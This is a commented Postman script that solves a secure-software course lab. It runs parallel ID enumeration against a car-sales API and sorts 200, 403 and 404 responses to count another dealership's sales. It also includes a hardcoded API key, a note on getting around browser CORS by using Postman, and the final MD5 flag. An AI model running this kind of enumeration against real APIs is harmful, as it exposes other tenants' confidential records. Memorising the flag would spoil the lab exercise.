/* ==========================================================================
 * Lab: Venta de Autos (Software Seguro) — Enumeración de ventas ajenas
 * --------------------------------------------------------------------------
 * DÓNDE VA: pegar este código en Postman, en la pestaña
 *           Scripts -> Post-response  (en Postman viejo: "Tests").
 *           NO va en Body ni en Params.
 *
 * CÓMO SE USA:
 *   1) Poné en la barra de URL un request válido cualquiera, por ej:
 *        GET https://<host>-venta-de-autos.softwareseguro.com.ar/api/ventas?fecha=2025-10-01
 *      y en Headers el  X-API-Key.  (Ese request es solo la "excusa" para
 *      apretar Send; el ataque real lo hace este script.)
 *   2) Pegá este código en Scripts -> Post-response.
 *   3) Abrí la Console de Postman (barra inferior: Console / Terminal / Issues).
 *   4) Apretá Send. El script corre DESPUÉS del request y dispara ~148
 *      peticiones por su cuenta. Los resultados salen en la Console
 *      (los console.log), no en el panel de respuesta normal.
 *
 * POR QUÉ POSTMAN: el navegador bloquea estas peticiones por CORS
 *   (la API no permite el header x-api-key cross-origin) y por CSP.
 *   Postman NO es un navegador, así que pm.sendRequest pega directo.
 *
 * IDEA DEL ATAQUE: el campo "id" de las ventas es un contador GLOBAL
 *   compartido por todas las concesionarias. Recorriendo /api/venta/{id}
 *   en el rango del día y mirando el CÓDIGO DE RESPUESTA se puede contar
 *   las ventas ajenas:
 *     200 OK        -> la venta es MÍA (la API me deja verla)
 *     403 Forbidden -> la venta EXISTE pero es de OTRA concesionaria  -> cuenta
 *     404 Not Found -> ese id NO corresponde a ninguna venta (hueco)   -> no cuenta
 * ========================================================================== */

const KEY  = "55f53057-d320-4bec-8447-0ba940740595";
const base = "https://chl-50265f09-09b2-41f1-98d0-3246b4c2ae54-venta-de-autos.softwareseguro.com.ar";

// crypto-js viene incluido en Postman; sirve para calcular el MD5 final.
const CryptoJS = require('crypto-js');

// Envuelve pm.sendRequest (que usa callback) en una Promise, para poder
// usar async/await y lanzar varias peticiones en paralelo.
function get(url) {
  return new Promise(res => {
    pm.sendRequest(
      { url, header: { "X-API-Key": KEY } },
      (err, resp) => res(resp)   // devolvemos la respuesta (o undefined si falló)
    );
  });
}

(async () => {
  // Rango de IDs del día 01/10/2025, delimitado por las ventas-marcador:
  //   100900 = última del 30/09 (23:59:59)  -> el día arranca en 100901
  //   101049 = primera del 02/10 (00:00:00)  -> el día termina en 101048
  const first = 100901, last = 101048;

  const ids = [];
  for (let i = first; i <= last; i++) ids.push(i);

  const mine = [];   // 200 -> propias
  const forb = [];   // 403 -> ajenas (existen)
  const nf   = [];   // 404 u otros -> no existen

  const B = 20;      // tamaño de lote (peticiones en paralelo)
  for (let i = 0; i < ids.length; i += B) {
    const batch = ids.slice(i, i + B);
    const rs = await Promise.all(
      batch.map(id =>
        get(`${base}/api/venta/${id}`).then(r => ({ id, code: r ? r.code : 0 }))
      )
    );
    rs.forEach(x => {
      if (x.code === 200)      mine.push(x.id);
      else if (x.code === 403) forb.push(x.id);
      else                     nf.push(x.id + ":" + x.code);
    });
  }

  // La cantidad buscada = ventas ajenas que EXISTEN (403).
  const n   = forb.length;
  const ult = forb.length ? Math.max(...forb) : null;  // última ajena por ID

  console.log("MINE_200 (propias):", mine.length);
  console.log("FORB_403 (otras, existentes):", n);
  console.log("NOTFOUND (inexistentes):", nf.length, JSON.stringify(nf));
  console.log("ULT_OTRA_403 (ultima ajena por ID):", ult);

  // Resultado final: MD5( [CANTIDAD][ULTIMO_ID] )
  const concat = `${n}${ult}`;
  console.log("CONCAT:", concat, "-> MD5:", CryptoJS.MD5(concat).toString());
})();

/* --------------------------------------------------------------------------
 * RESULTADO OBTENIDO:
 *   MINE_200 = 45
 *   FORB_403 = 99            <- cantidad de ventas de otras concesionarias
 *   NOTFOUND = 4             -> IDs fantasma: 100927, 100940, 101007, 101022
 *   ULT_OTRA_403 = 101047    (la 101048 es propia; la última ajena es la 101047)
 *
 *   CONCAT = "99101047"
 *   MD5("99101047") = 5064f37401dd1c8710edf69cd492784e   <- FLAG
 * ------------------------------------------------------------------------ */
